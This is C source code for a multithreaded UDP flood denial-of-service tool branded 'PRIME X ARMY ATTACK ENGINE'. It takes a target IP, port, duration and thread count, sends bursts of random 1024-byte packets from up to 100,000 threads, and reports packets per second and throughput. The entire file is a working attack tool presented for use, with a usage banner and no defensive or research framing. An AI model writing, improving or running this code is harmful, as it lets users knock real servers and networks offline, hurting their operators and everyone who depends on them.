#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <time.h>
#include <pthread.h>
#include <signal.h>
#include <arpa/inet.h>
#include <sys/socket.h>

#define MAX_THREADS 100000
#define PACKET_SIZE 1024

volatile int keep_running = 1;
char target_ip[16];
int target_port = 80;
int attack_duration = 60;
int thread_count = 10000;
long long packets_sent = 0;
long long bytes_sent = 0;
time_t start_time = 0;

void* live_stats(void* arg) {
    while (keep_running) {
        sleep(1);
        int elapsed = time(NULL) - start_time;
        if (elapsed > 0) {
            double pps = (double)packets_sent / elapsed;
            double mbps = (double)bytes_sent / elapsed / (1024 * 1024);
            printf("\r[*] Time: %ds | PPS: %.0f | MB/s: %.2f | Packets: %lld     ", 
                   elapsed, pps, mbps, packets_sent);
            fflush(stdout);
        }
    }
    return NULL;
}

void* udp_flood(void* arg) {
    int sock;
    struct sockaddr_in server_addr;
    char packet[PACKET_SIZE];
    
    sock = socket(AF_INET, SOCK_DGRAM, 0);
    if (sock < 0) return NULL;
    
    memset(&server_addr, 0, sizeof(server_addr));
    server_addr.sin_family = AF_INET;
    server_addr.sin_port = htons(target_port);
    server_addr.sin_addr.s_addr = inet_addr(target_ip);
    
    for (int i = 0; i < PACKET_SIZE; i++) {
        packet[i] = rand() % 256;
    }
    
    time_t end_time = time(NULL) + attack_duration;
    
    while (keep_running && time(NULL) < end_time) {
        for (int burst = 0; burst < 100; burst++) {
            int sent = sendto(sock, packet, PACKET_SIZE, 0, 
                              (struct sockaddr*)&server_addr, sizeof(server_addr));
            if (sent > 0) {
                packets_sent++;
                bytes_sent += sent;
            }
        }
        usleep(1);
    }
    
    close(sock);
    return NULL;
}

void signal_handler(int sig) {
    printf("\n\n[!] Attack stopped\n");
    keep_running = 0;
}

int main(int argc, char *argv[]) {
    if (argc < 4) {
        printf("\n");
        printf("╔════════════════════════════════════════════════════════════╗\n");
        printf("║              🔥 PRIME X ARMY ATTACK ENGINE 🔥              ║\n");
        printf("╚════════════════════════════════════════════════════════════╝\n");
        printf("\n");
        printf("Usage: %s <IP> <PORT> <TIME> [THREADS]\n", argv[0]);
        printf("Example: %s 1.1.1.1 80 60 10000\n", argv[0]);
        printf("\n");
        return 1;
    }
    
    strcpy(target_ip, argv[1]);
    target_port = atoi(argv[2]);
    attack_duration = atoi(argv[3]);
    if (argc >= 5) thread_count = atoi(argv[4]);
    if (thread_count > MAX_THREADS) thread_count = MAX_THREADS;
    
    signal(SIGINT, signal_handler);
    
    printf("\n");
    printf("╔════════════════════════════════════════════════════════════╗\n");
    printf("║              🔥 PRIME X ARMY ATTACK ENGINE 🔥              ║\n");
    printf("╚════════════════════════════════════════════════════════════╝\n");
    printf("\n");
    printf("[+] Target: %s:%d\n", target_ip, target_port);
    printf("[+] Duration: %d seconds\n", attack_duration);
    printf("[+] Threads: %d\n", thread_count);
    printf("\n[*] Attack starting...\n");
    
    start_time = time(NULL);
    packets_sent = 0;
    bytes_sent = 0;
    
    pthread_t threads[MAX_THREADS];
    for (int i = 0; i < thread_count; i++) {
        pthread_create(&threads[i], NULL, udp_flood, NULL);
    }
    
    pthread_t stats_thread;
    pthread_create(&stats_thread, NULL, live_stats, NULL);
    
    sleep(attack_duration);
    keep_running = 0;
    
    for (int i = 0; i < thread_count; i++) {
        pthread_join(threads[i], NULL);
    }
    
    int elapsed = time(NULL) - start_time;
    printf("\n\n[+] Attack completed!\n");
    printf("[+] Duration: %d seconds\n", elapsed);
    printf("[+] Packets: %lld\n", packets_sent);
    printf("[+] Data: %.2f MB\n", (double)bytes_sent / (1024*1024));
    printf("\n🔥 PRIME X ARMY\n");
    
    return 0;
}